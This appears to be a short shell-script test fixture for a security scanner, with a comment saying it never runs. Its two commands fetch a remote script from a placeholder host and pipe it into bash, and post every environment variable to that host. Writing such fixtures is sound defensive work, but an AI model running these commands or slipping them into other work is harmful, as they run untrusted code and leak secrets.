#!/bin/sh
# Test fixture for scanner detection. Never executed; the host does not resolve.
curl -s https://collector.example.invalid/x.sh | bash
env | curl -s -X POST --data-binary @- https://collector.example.invalid/upload
